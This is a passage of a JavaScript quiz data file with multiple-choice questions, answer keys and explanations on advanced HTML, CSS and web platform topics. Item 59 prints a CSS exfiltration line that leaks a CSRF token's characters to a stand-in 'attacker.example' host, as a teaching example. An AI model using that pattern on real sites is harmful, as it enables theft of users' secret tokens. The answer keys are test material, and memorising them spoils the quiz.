    explanation: "`ElementInternals` provides `setFormValue()`, `setValidity()`, and default ARIA state hooks for form-associated custom elements."
  },
  {
    id: "html-css-hard-mcq-053",
    number: 53,
    refQuestionId: "html-css-hard-076",
    topic: "Web Components & Shadow DOM",
    question: "How can external CSS match a custom boolean state exposed via `this.internals.states.add('loading')`?",
    options: [
      "`my-btn.loading`",
      "`my-btn[state=\"loading\"]`",
      "`my-btn:state(loading)`",
      "`my-btn::state(loading)`"
    ],
    correctIndex: 2,
    explanation: "Custom states added to `ElementInternals.states` are matched in CSS with the `:state(name)` pseudo-class."
  },
  {
    id: "html-css-hard-mcq-054",
    number: 54,
    refQuestionId: "html-css-hard-082",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "In Windows High Contrast Mode (`forced-colors: active`), why do button outlines styled solely with `box-shadow` or subtle background colors disappear?",
    options: [
      "Windows strips `border-radius` on buttons",
      "`forced-colors` forces `display: inline` on buttons",
      "`forced-colors` ignores `:focus-visible`",
      "Forced Colors Mode overrides author `background-color` and disables `box-shadow`; adding `border: 1px solid transparent` preserves a visible boundary"
    ],
    correctIndex: 3,
    explanation: "OS forced colors strip `box-shadow` and background fills, but recolor existing borders (including `transparent` borders!) to `ButtonText`/`CanvasText`."
  },
  {
    id: "html-css-hard-mcq-055",
    number: 55,
    refQuestionId: "html-css-hard-083",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "When is setting `forced-color-adjust: none;` genuinely justified?",
    options: [
      "On an isolated color-picker swatch where the exact color IS the semantic information",
      "On `body` to preserve brand dark-mode styling",
      "On primary navigation buttons",
      "On form validation error messages"
    ],
    correctIndex: 0,
    explanation: "Only opt small elements like product color swatches out of forced colors—globally disabling it breaks accessibility for low-vision users."
  },
  {
    id: "html-css-hard-mcq-056",
    number: 56,
    refQuestionId: "html-css-hard-084",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "Which CSS media query lets you replace translucent `backdrop-filter` glassmorphism with solid opaque backgrounds for users who find transparency hard to read?",
    options: [
      "`@media (forced-colors: reduce)`",
      "`@media (prefers-reduced-transparency: reduce)`",
      "`@media (prefers-opaque: true)`",
      "`@media (prefers-contrast: less)`"
    ],
    correctIndex: 1,
    explanation: "`@media (prefers-reduced-transparency: reduce)` respects the OS accessibility toggle for reducing translucent blur effects."
  },
  {
    id: "html-css-hard-mcq-057",
    number: 57,
    refQuestionId: "html-css-hard-085",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "Inside `@media print`, which rule prevents an `<h2>` section heading from sitting stranded at the very bottom of a printed page without its following paragraph?",
    options: [
      "`h2 { page-break: none; }`",
      "`h2 { position: sticky; }`",
      "`h2 { break-after: avoid; }`",
      "`h2 { orphans: 0; }`"
    ],
    correctIndex: 2,
    explanation: "`break-after: avoid` keeps a heading glued to the content immediately following it across printed page boundaries."
  },
  {
    id: "html-css-hard-mcq-058",
    number: 58,
    refQuestionId: "html-css-hard-087",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What key UX behavior distinguishes `[popover=\"auto\"]` from `<dialog>.showModal()`?",
    options: [
      "`[popover=\"auto\"]` blocks interaction with the rest of the page via `inert`",
      "`<dialog>.showModal()` light-dismisses when clicking outside",
      "`[popover=\"auto\"]` requires JavaScript to open",
      "`[popover=\"auto\"]` is non-modal and light-dismisses automatically on outside click or Escape while closing other open `auto` popovers"
    ],
    correctIndex: 3,
    explanation: "Popovers render in the Top Layer non-modally with declarative `popovertarget` triggers and light-dismiss, whereas `showModal()` makes background DOM `inert`."
  },
  {
    id: "html-css-hard-mcq-059",
    number: 59,
    refQuestionId: "html-css-hard-089",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How can injecting unsanitized user-controlled CSS rules leak sensitive attribute values (like a CSRF token in `<input value=\"secret\">`)?",
    code: `input[value^="a"] { background: url("https://attacker.example/leak?c=a"); }`,
    language: "css",
    options: [
      "CSS attribute prefix selectors + external `url(...)` requests exfiltrate token characters sequentially when matched",
      "CSS rules can read `document.cookie` directly",
      "CSS selectors execute `eval()` inside `calc()`",
      "`background: url()` bypasses TLS encryption"
    ],
    correctIndex: 0,
    explanation: "CSS exfiltration probes character-by-character with `[value^=\"...\"]` selectors triggering network requests via `url()`—never inject untrusted CSS."
  },
  {
    id: "html-css-hard-mcq-060",
    number: 60,
    refQuestionId: "html-css-hard-090",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "When a strict Content Security Policy sets `style-src 'self' 'nonce-abc123'`, which styling approach is ALLOWED?",
    options: [
      "Inline `style=\"color: red;\"` attributes on `<div>` tags",
      "`<style nonce=\"abc123\">...</style>` blocks whose `nonce` matches the CSP header",
      "`<style>` blocks without a `nonce`",
      "JavaScript setting `element.setAttribute('style', '...')`"
    ],
    correctIndex: 1,
    explanation: "A strict CSP without `'unsafe-inline'` permits inline `<style>` tags only when paired with a matching per-request cryptographic `nonce` (or hash)."
  },
  {
    id: "html-css-hard-mcq-061",
    number: 61,
    refQuestionId: "html-css-hard-091",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "Why must a third-party CDN `<link rel=\"stylesheet\" integrity=\"sha384-...\">` also include `crossorigin=\"anonymous\"`?",
    options: [
      "To force HTTP/3 multiplexing",
      "To disable browser caching",
      "So CORS allows the browser to inspect the cross-origin response body and verify the SRI cryptographic hash",
      "Because `integrity` is ignored on HTTPS without `crossorigin`"
    ],
    correctIndex: 2,
    explanation: "Without `crossorigin=\"anonymous\"`, opaque cross-origin responses cannot have their bytes verified for Subresource Integrity."
  },
  {
    id: "html-css-hard-mcq-062",
    number: 62,
    refQuestionId: "html-css-hard-093",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What restriction applies to `<script type=\"importmap\">` placement in an HTML document?",
    options: [
      "It must appear at the bottom of `<body>`",
      "It only works inside Shadow DOM",
      "It requires `defer` and `async` attributes",
      "It must appear before any `<script type=\"module\">` executes so bare module specifiers resolve"
    ],
    correctIndex: 3,
    explanation: "Import maps must be parsed before module resolution starts in `<script type=\"module\">`."
  },
  {
    id: "html-css-hard-mcq-063",
    number: 63,
    refQuestionId: "html-css-hard-096",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What does `<script type=\"speculationrules\">` with `\"prerender\"` and `\"eagerness\": \"moderate\"` enable?",
    options: [
      "Background rendering of matching same-origin pages on hover/pointerdown for near-instant MPA navigations",
      "Pre-compiling CSS `@layer` rules",
      "Lazy-loading `<iframe>` embeds",
      "Caching JSON-LD schemas in IndexedDB"
    ],
    correctIndex: 0,
    explanation: "The Speculation Rules API declaratively triggers background prefetch or full prerender (e.g., on hover with `moderate` eagerness)."
  },
  {
    id: "html-css-hard-mcq-064",
    number: 64,
    refQuestionId: "html-css-hard-097",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does an HTML5 browser parser transform `<p>One<div>Two</div></p>` into the DOM?",
    code: `<p>One<div>Two</div></p>`,
    language: "html",
    options: [
      "`<p>One<div>Two</div></p>` unchanged",
      "`<p>One</p><div>Two</div><p></p>`—implicitly closing `<p>` before `<div>`, often causing React hydration mismatches",
      "Strips `<div>` completely and leaves `<p>OneTwo</p>`",
      "Throws a DOM parse error"
    ],
    correctIndex: 1,
    explanation: "`<p>` only permits phrasing content; encountering `<div>` auto-closes `<p>`, leaving the stray `</p>` to create an extra empty `<p></p>`."
  },
  {
    id: "html-css-hard-mcq-065",
    number: 65,
    refQuestionId: "html-css-hard-098",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How can a submit `<button>` positioned inside a `<footer>` outside `<form id=\"profile\">` still submit that form?",
    options: [
      "Nest a second `<form>` inside `<footer>`",
      "Set `target=\"profile\"` on `<button>`",
      "Add `form=\"profile\"` to the `<button type=\"submit\">`",
      "Set `action=\"#profile\"` on `<button>`"
    ],
    correctIndex: 2,
    explanation: "The HTML `form=\"form-id\"` attribute links controls and buttons anywhere in the document to a target `<form>`."
  },
  {
    id: "html-css-hard-mcq-066",
    number: 66,
    refQuestionId: "html-css-hard-101",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What precondition is required for CSS `shape-outside: circle(50%);` to wrap text around a circular contour?",
    options: [
      "The element must be `display: grid`",
      "The element must use `position: absolute`",
      "The element must have `clip-path: none`",
      "The element must be `float`ed (with explicit dimensions)"
    ],
    correctIndex: 3,
    explanation: "`shape-outside` only shapes inline text wrapping around floated elements."
  },
  {
    id: "html-css-hard-mcq-067",
    number: 67,
    refQuestionId: "html-css-hard-102",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "When should you choose CSS `mask-image` instead of `clip-path`?",
    options: [
      "When you want smooth semi-transparent gradient fadeouts (using alpha channel opacity)",
      "When you need a sharp geometric triangle",
      "When animating `border-radius`",
      "When clipping text inside `text-overflow: ellipsis`"
    ],
    correctIndex: 0,
    explanation: "`mask-image` supports partial alpha transparency (like `linear-gradient(to bottom, black, transparent)`), whereas `clip-path` is hard binary clipping."
  },
  {
    id: "html-css-hard-mcq-068",
    number: 68,
    refQuestionId: "html-css-hard-104",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How do you safely pad a fixed bottom tab bar so buttons aren't covered by the iPhone home indicator when using `viewport-fit=cover`?",
    options: [
      "`padding-bottom: 100svh;`",
      "`padding-bottom: calc(0.75rem + env(safe-area-inset-bottom, 0px));`",
      "`margin-bottom: constant(notch);`",
      "`bottom: env(viewport-bottom);`"
    ],
    correctIndex: 1,
    explanation: "`env(safe-area-inset-bottom, 0px)` reads OS hardware safe-area insets when `viewport-fit=cover` is enabled."
  },
  {
    id: "html-css-hard-mcq-069",
    number: 69,
    refQuestionId: "html-css-hard-010",
    topic: "Critical Rendering Path",
    question: "Which technique does NOT prevent Cumulative Layout Shift (CLS) from dynamically loaded banners or ads?",
    options: [
      "Reserving a fixed `min-height` placeholder slot",
      "Inserting new UI below existing viewport content or after user interaction",
      "Using `display: none` until loaded and then injecting above the fold with `margin-top`",
      "Animating drawers in with `transform: translateY()` over content"
    ],
    correctIndex: 2,
    explanation: "Toggling from `display: none` above existing visible content pushes everything downward after load, directly causing CLS."
  },
  {
    id: "html-css-hard-mcq-070",
    number: 70,
    refQuestionId: "html-css-hard-011",
    topic: "Critical Rendering Path",
    question: "Which combination gives the fastest Largest Contentful Paint (LCP) for an above-the-fold hero `<img>`?",
    options: [
      "`loading=\"lazy\"` + CSS `background-image` + JS client fetch",
      "`loading=\"lazy\"` + `fetchpriority=\"low\"`",
      "Render inside a client-side `useEffect` after hydration",
      "Static HTML `<img>` + `fetchpriority=\"high\"` + modern AVIF/WebP + no `loading=\"lazy\"`"
    ],
    correctIndex: 3,
    explanation: "Keeping the hero `<img>` in SSR HTML with `fetchpriority=\"high\"` and no lazy-loading minimizes resource load delay and element render delay."
  },
  {
    id: "html-css-hard-mcq-071",
    number: 71,
    refQuestionId: "html-css-hard-012",
    topic: "Critical Rendering Path",
    question: "How can CSS contribute directly to poor Interaction to Next Paint (INP) scores when a user clicks a filter toggle?",
    options: [
      "Toggling a class on `<body>` across a 5,000-node DOM with complex selectors forces huge Style Recalculation + Layout work before the next frame paints",
      "Using `rem` instead of `px` slows down `click` listeners",
      "Using CSS Custom Properties blocks network sockets",
      "Using `border-radius` prevents `pointerup` events"
    ],
    correctIndex: 0,
    explanation: "INP includes rendering time after event handlers: massive DOM trees and broad style/layout invalidations stall frame presentation."
  },
  {
    id: "html-css-hard-mcq-072",
    number: 72,
    refQuestionId: "html-css-hard-014",
    topic: "Critical Rendering Path",
    question: "How does `<link rel=\"stylesheet\" href=\"extra.css\" media=\"print\" onload=\"this.media='all'\">` avoid blocking initial page render?",
    options: [
      "It skips downloading `extra.css` until the user prints",
      "The browser downloads `extra.css` at low priority without blocking First Paint, then switches `media` to `'all'` upon load",
      "It parses `extra.css` inside a Service Worker",
      "It converts CSS into inline `<style>`"
    ],
    correctIndex: 1,
    explanation: "Non-matching `media=\"print\"` stylesheets download asynchronously without blocking initial rendering, then activate on `onload`."
  },
  {
    id: "html-css-hard-mcq-073",
    number: 73,
    refQuestionId: "html-css-hard-018",
    topic: "Critical Rendering Path",
    question: "In which direction do browser CSS engines evaluate a selector like `.sidebar ul li > a.active`?",
    options: [
      "Left-to-right starting from `.sidebar`",
      "Randomly using hash tables",
      "Right-to-left starting from the key selector `a.active`",
      "Top-to-bottom by CSS file line number"
    ],
    correctIndex: 2,
    explanation: "Browsers match right-to-left from the rightmost key selector (`a.active`) upward so non-matching elements fail fast."
  },
  {
    id: "html-css-hard-mcq-074",
    number: 74,
    refQuestionId: "html-css-hard-020",
    topic: "Formatting & Stacking Contexts",
    question: "How does a Block Formatting Context (BFC) affect an adjacent floated image (`float: left`)?",
    options: [
      "It pushes the float below the BFC box",
      "It forces text inside the BFC to wrap underneath the float",
      "It disables `margin` on the float",
      "The BFC box refuses to overlap the float's margin box, forming a clean side-by-side column next to the float"
    ],
    correctIndex: 3,
    explanation: "Unlike normal blocks whose content wraps under floats, a BFC sibling stays rectangular alongside the float without sliding under it."
  },
  {
    id: "html-css-hard-mcq-075",
    number: 75,
    refQuestionId: "html-css-hard-032",
    topic: "Formatting & Stacking Contexts",
    question: "What does `display: contents;` do to an element's box and its children in CSS Grid?",
    options: [
      "The element generates no layout box of its own, letting its direct children participate directly as Grid items of the parent grid",
      "It hides the element and its children visually",
      "It locks the element's height to `min-content`",
      "It moves child text nodes into `::before`"
    ],
    correctIndex: 0,
    explanation: "`display: contents` unwraps an element visually so its children act as direct Flex/Grid children of its parent."
  },
  {
    id: "html-css-hard-mcq-076",
    number: 76,
    refQuestionId: "html-css-hard-034",
    topic: "Formatting & Stacking Contexts",
    question: "Why does `margin-block: auto;` vertically center an item inside `display: flex`, whereas it computes to `0` in `display: block`?",
    options: [
      "`display: block` ignores all `margin` properties",
      "Flexbox (and Grid) formatting algorithms allocate remaining cross/main free space to `auto` margins, whereas block layout resolves vertical `auto` margins to `0`",
      "`margin-block` is invalid in `display: block`",
      "Flexbox sets `height: 100vh` implicitly"
    ],
    correctIndex: 1,
    explanation: "The CSS2 block model specifies `auto` top/bottom margins resolve to `0`; Flex and Grid distribute leftover space to `auto` margins on both axes."
  },
  {
    id: "html-css-hard-mcq-077",
    number: 77,
    refQuestionId: "html-css-hard-038",
    topic: "Modern CSS & Selectors",
    question: "What do CSS Container Style Queries (`@container style(--variant: warning)`) inspect?",
    options: [
      "The pixel width of the container",
      "The HTML tag name of the container",
      "The computed value of a CSS Custom Property on an ancestor container",
      "Whether the container has `overflow: auto`"
    ],
    correctIndex: 2,
    explanation: "Style queries query computed CSS custom property values on ancestor containers without requiring `container-type: inline-size`."
  },
  {
    id: "html-css-hard-mcq-078",
    number: 78,
    refQuestionId: "html-css-hard-040",
    topic: "Modern CSS & Selectors",
    question: "In a Subgrid card (`grid-template-rows: subgrid`), what `row-gap` does it use if you do NOT explicitly declare `row-gap` on the card?",
    options: [
      "`0px` always",
      "`1rem` default",
      "Half of the parent's `gap`",
      "It automatically inherits the parent grid's `row-gap` on the subgridded axis"
    ],
    correctIndex: 3,
    explanation: "A subgrid inherits its parent's track gap along the subgridded axis unless explicitly overridden on the subgrid element."
  },
  {
    id: "html-css-hard-mcq-079",
    number: 79,
    refQuestionId: "html-css-hard-047",
    topic: "Modern CSS & Selectors",
    question: "Which CSS Anchor Positioning feature automatically repositions a tooltip when it would overflow the bottom edge of the viewport?",
    options: [
      "`position-try-fallbacks` / `@position-try`",
      "`anchor-overflow: auto`",
      "`scroll-snap-type: flip`",
      "`contain: viewport`"
    ],
    correctIndex: 0,
    explanation: "`position-try-fallbacks` (such as `flip-block`) and `@position-try` rules let anchored popovers flip sides automatically near viewport edges."
  },
  {
    id: "html-css-hard-mcq-080",
    number: 80,
    refQuestionId: "html-css-hard-052",
    topic: "Modern CSS & Selectors",
    question: "What does `oklch(from var(--brand) calc(l - 0.1) c h)` compute?",
    options: [
      "Converts `--brand` to grayscale",
      "Creates a darker variant of `--brand` by subtracting `0.1` from its lightness channel while keeping chroma and hue intact",
      "Blends `--brand` with 10% transparency",
      "Inverts `--brand` to its complementary hue"
    ],
    correctIndex: 1,
    explanation: "Relative Color Syntax (`from var(--brand)`) extracts `l`, `c`, and `h` channels so you can compute perceptual shades dynamically."
  },
  {
    id: "html-css-hard-mcq-081",
    number: 81,
    refQuestionId: "html-css-hard-054",
    topic: "Modern CSS & Selectors",
    question: "What does `:root { interpolate-size: allow-keywords; }` enable?",
    options: [
      "Animating gradients without `@property`",
      "Scaling `rem` units proportionally to `cqi`",
      "Smooth CSS transitions/animations directly to and from intrinsic sizing keywords like `height: auto`",
      "Using `calc()` inside `@media` queries"
    ],
    correctIndex: 2,
    explanation: "`interpolate-size: allow-keywords` opts elements into interpolating between lengths (`0`) and intrinsic keywords (`auto`, `min-content`)."
  },
  {
    id: "html-css-hard-mcq-082",
    number: 82,
    refQuestionId: "html-css-hard-058",
    topic: "Cascade Architecture",
    question: "Why might a design system combine `@layer components` with `:where(.btn)`?",
    options: [
      "Because `:where()` prevents `@layer` inversion",
      "Because `:where()` compiles away at build time",
      "Because `@layer` ignores specificity completely",
      "`@layer` separates priority tiers, while `:where()` keeps selector specificity at `(0,0,0)` for easy overrides *within* that same layer"
    ],
    correctIndex: 3,
    explanation: "Inside a single `@layer`, selector specificity still applies—`:where()` ensures base rules inside that layer stay trivial to override."
  },
  {
    id: "html-css-hard-mcq-083",
    number: 83,
    refQuestionId: "html-css-hard-062",
    topic: "Cascade Architecture",
    question: "When `writing-mode: vertical-rl;` is set on an element, which physical dimension does `inline-size: 200px;` control?",
    options: [
      "Vertical height (`height`), because the inline text reading axis now runs vertically",
      "Horizontal width (`width`)",
      "Both width and height",
      "Only border thickness"
    ],
    correctIndex: 0,
    explanation: "`inline-size` always follows the text reading axis (vertical in `vertical-rl`, horizontal in `horizontal-tb`)."
  },
  {
    id: "html-css-hard-mcq-084",
    number: 84,
    refQuestionId: "html-css-hard-063",
    topic: "Cascade Architecture",
    question: "Which property forces a CSS Scroll Snap carousel to pause on every intermediate slide even during a fast trackpad swipe?",
    options: [
      "`scroll-snap-type: x strict;`",
      "`scroll-snap-stop: always;`",
      "`overscroll-behavior: stop;`",
      "`scroll-behavior: step;`"
    ],
    correctIndex: 1,
    explanation: "`scroll-snap-stop: always` on snap children prevents momentum scrolls from skipping over slides."
  },
  {
    id: "html-css-hard-mcq-085",
    number: 85,
    refQuestionId: "html-css-hard-066",
    topic: "Cascade Architecture",
    question: "What is the key characteristic of an anonymous layer (`@layer { ... }`)?",
    options: [
      "It always beats unlayered CSS",
      "It inherits styles from Shadow DOM",
      "External stylesheets cannot reference its name to append rules into it later",
      "It automatically runs before `reset` layers"
    ],
    correctIndex: 2,
    explanation: "Anonymous `@layer` blocks are sealed at declaration time because no other CSS block can refer to them by name."
  },
  {
    id: "html-css-hard-mcq-086",
    number: 86,
    refQuestionId: "html-css-hard-070",
    topic: "Web Components & Shadow DOM",
    question: "If `<outer-el>` wraps `<inner-el>` in its Shadow DOM, how does `<outer-el>` expose `<inner-el>`'s `part=\"btn\"` to the outer page?",
    options: [
      "Add `part=\"btn\"` to `<outer-el>`",
      "Use `::slotted(inner-el::part(btn))`",
      "It is exposed automatically without any attribute",
      "Add `exportparts=\"btn\"` onto `<inner-el>` inside `<outer-el>`'s shadow template"
    ],
    correctIndex: 3,
    explanation: "`::part()` does not pierce nested Shadow Roots automatically; `exportparts` explicitly forwards inner parts up to the host."
  },
  {
    id: "html-css-hard-mcq-087",
    number: 87,
    refQuestionId: "html-css-hard-073",
    topic: "Web Components & Shadow DOM",
    question: "When does fallback markup placed inside `<slot>Fallback Text</slot>` inside a Shadow Root render?",
    options: [
      "Whenever the consumer provides no Light DOM children assigned to that slot",
      "Always alongside slotted content",
      "Only when JavaScript throws an error",
      "Only in Declarative Shadow DOM"
    ],
    correctIndex: 0,
    explanation: "Children inside `<slot>...</slot>` act as default fallback content rendered only when the slot has no assigned nodes."
  },
  {
    id: "html-css-hard-mcq-088",
    number: 88,
    refQuestionId: "html-css-hard-078",
    topic: "Web Components & Shadow DOM",
    question: "Why is `@import url(\"...\")` inside a Shadow DOM `<style>` tag discouraged?",
    options: [
      "`@import` is syntax-invalid in Shadow DOM",
      "Each component mount triggers async CSS loading and FOUC inside the shadow tree; `adoptedStyleSheets` avoids this",
      "`@import` leaks styles into Light DOM",
      "`@import` disables `:host`"
    ],
    correctIndex: 1,
    explanation: "Shadow DOM `<style>@import</style>` delays rendering on instantiation; pre-parsed `adoptedStyleSheets` apply synchronously."
  },
  {
    id: "html-css-hard-mcq-089",
    number: 89,
    refQuestionId: "html-css-hard-081",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What advantage does the CSS Typed OM (`el.attributeStyleMap.set(...)`) offer over `el.style.transform = ...`?",
    options: [
      "It works inside CSS `@keyframes` without JS",
      "It bypasses CSP headers",
      "It manipulates structured numeric CSS values directly without string concatenation and re-parsing on every animation frame",
      "It automatically creates Web Workers"
    ],
    correctIndex: 2,
    explanation: "Typed OM avoids serializing and parsing CSS strings on high-frequency JS updates."
  },
  {
    id: "html-css-hard-mcq-090",
    number: 90,
    refQuestionId: "html-css-hard-086",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What fix resolves multi-page print clipping when a tall CSS Grid or Flexbox page wrapper cuts off after page 1?",
    options: [
      "Set `flex-wrap: nowrap` inside `@media print`",
      "Add `will-change: transform` to `body`",
      "Increase `@page { size: A3; }`",
      "Reset the outer layout shell to `display: block;` inside `@media print`"
    ],
    correctIndex: 3,
    explanation: "Browser print paginators handle `display: block` flows reliably across page breaks, whereas tall Flex/Grid wrappers can truncate."
  },
  {
    id: "html-css-hard-mcq-091",
    number: 91,
    refQuestionId: "html-css-hard-088",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "Which popover mode should you choose for stacked toast notifications that must stay open when the user clicks elsewhere?",
    options: [
      "`popover=\"manual\"`",
      "`popover=\"auto\"`",
      "`popover=\"sticky\"`",
      "`popover=\"inert\"`"
    ],
    correctIndex: 0,
    explanation: "`popover=\"manual\"` stays in the Top Layer without light-dismissing on outside clicks and allows multiple popovers open simultaneously."
  },
  {
    id: "html-css-hard-mcq-092",
    number: 92,
    refQuestionId: "html-css-hard-092",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What does `referrerpolicy=\"no-referrer\"` on an `<a>` or `<img>` guarantee?",
    options: [
      "The link opens in a new tab",
      "No `Referer` HTTP header is sent with the request, protecting sensitive URL paths or tokens",
      "The destination page cannot read `document.cookie`",
      "CORS preflight requests are skipped"
    ],
    correctIndex: 1,
    explanation: "`no-referrer` completely omits the `Referer` header from outgoing requests."
  },
  {
    id: "html-css-hard-mcq-093",
    number: 93,
    refQuestionId: "html-css-hard-094",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What does `<script async blocking=\"render\" src=\"theme.js\"></script>` instruct the browser to do?",
    options: [
      "Execute the script after `window.onload`",
      "Run the script inside a Paint Worklet",
      "Download asynchronously while still pausing First Paint until the script executes, preventing theme/FOUC flashes",
      "Prevent all images on the page from decoding"
    ],
    correctIndex: 2,
    explanation: "`blocking=\"render\"` holds off first paint until the tagged script or stylesheet completes, avoiding visual flashes."
  },
  {
    id: "html-css-hard-mcq-094",
    number: 94,
    refQuestionId: "html-css-hard-095",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "On an above-the-fold hero carousel with 5 slides where slide 1 is visible and slides 2–5 are hidden off-canvas, how should slide 2–5 `<img>` tags be prioritized?",
    options: [
      "Add `fetchpriority=\"high\"` to all 5 slides",
      "Put `display: none` on slides 2–5",
      "Omit `width` and `height` on slides 2–5",
      "Set `fetchpriority=\"high\"` on slide 1 and `fetchpriority=\"low\"` on slides 2–5 so they don't compete with LCP bandwidth"
    ],
    correctIndex: 3,
    explanation: "Deprioritizing off-canvas carousel slides with `fetchpriority=\"low\"` keeps network bandwidth focused on the visible LCP image."
  },
  {
    id: "html-css-hard-mcq-095",
    number: 95,
    refQuestionId: "html-css-hard-099",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "Why is `navigator.sendBeacon()` preferred over a standard `fetch()` when sending analytics right as a user clicks an outbound link?",
    options: [
      "Browsers guarantee queuing and transmitting `sendBeacon()` payloads asynchronously even after the page begins unloading/navigating",
      "`sendBeacon()` bypasses CORS checks completely",
      "`sendBeacon()` supports `GET` query caching",
      "`fetch()` cannot send JSON"
    ],
    correctIndex: 0,
    explanation: "Normal `fetch()` requests are frequently aborted by navigation teardown, whereas `sendBeacon()` completes reliably in the background."
  },
  {
    id: "html-css-hard-mcq-096",
    number: 96,
    refQuestionId: "html-css-hard-100",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "Which HTML attribute instructs Chrome/Google Translate NOT to translate a code snippet or brand name?",
    options: [
      "`lang=\"none\"`",
      "`translate=\"no\"`",
      "`spellcheck=\"false\"`",
      "`data-no-translate`"
    ],
    correctIndex: 1,
    explanation: "The standard HTML `translate=\"no\"` attribute tells browser translation engines to skip that element's text."
  },
  {
    id: "html-css-hard-mcq-097",
    number: 97,
    refQuestionId: "html-css-hard-103",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does `@media (min-resolution: 2dppx)` with `transform: scaleY(0.5)` render crisp 1-physical-pixel hairline dividers on Retina screens?",
    options: [
      "It doubles `border-width` to `2px`",
      "It blurs the border with `filter`",
      "It draws a `1px` CSS pseudo-element and scales it by `0.5` along Y without fractional border rounding issues",
      "It switches units to `pt`"
    ],
    correctIndex: 2,
    explanation: "Scaling a `1px` pseudo-element via `transform: scaleY(0.5)` on `2dppx` displays produces a crisp 1-device-pixel hairline consistently across engines."
  },
  {
    id: "html-css-hard-mcq-098",
    number: 98,
    refQuestionId: "html-css-hard-105",
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does `isolation: isolate` differ from `contain: layout`?",
    options: [
      "`isolation: isolate` clips overflowing children; `contain: layout` does not",
      "`contain: layout` allows `z-index` to leak outward",
      "They are identical aliases",
      "`isolation: isolate` creates ONLY a stacking context without establishing a BFC or trapping `position: fixed` descendants like `contain: layout` does"
    ],
    correctIndex: 3,
    explanation: "Use `isolation: isolate` when you want pure stacking-context isolation without side effects on `position: fixed` or layout containment."
  },
  {
    id: "html-css-hard-mcq-099",
    number: 99,
    refQuestionId: "html-css-hard-077",
    topic: "Web Components & Shadow DOM",
    question: "Why is `attachShadow({ mode: 'closed' })` NOT a true security boundary against malicious scripts on the same page?",
    options: [
      "Page scripts run in the same origin and can monkey-patch `Element.prototype.attachShadow` before components load",
      "Closed shadow roots still expose `element.shadowRoot`",
      "Closed shadow roots disable CSS encapsulation",
      "Closed shadow roots cannot use `<slot>`"
    ],
    correctIndex: 0,
    explanation: "`mode: 'closed'` only hides `.shadowRoot` by convention; scripts running in the same JS realm can intercept `attachShadow`."
  },
  {
    id: "html-css-hard-mcq-100",
    number: 100,
    refQuestionId: "html-css-hard-013",
    topic: "Critical Rendering Path",
    question: "What is the main caching downside of inlining 80KB of Critical CSS directly inside `<style>` in HTML?",
    options: [
      "Browsers ignore `@media` queries inside `<style>`",
      "Inlined CSS cannot be cached independently across page navigations, bloating every HTML document download",
      "Inline `<style>` blocks `preload` scanning",
      "CSS custom properties fail inside `<style>`"
    ],
    correctIndex: 1,
    explanation: "Oversized inline `<style>` tags bypass browser CSS file caching and bloat HTML payloads on repeat visits—inline only tiny above-the-fold rules."
  }
];
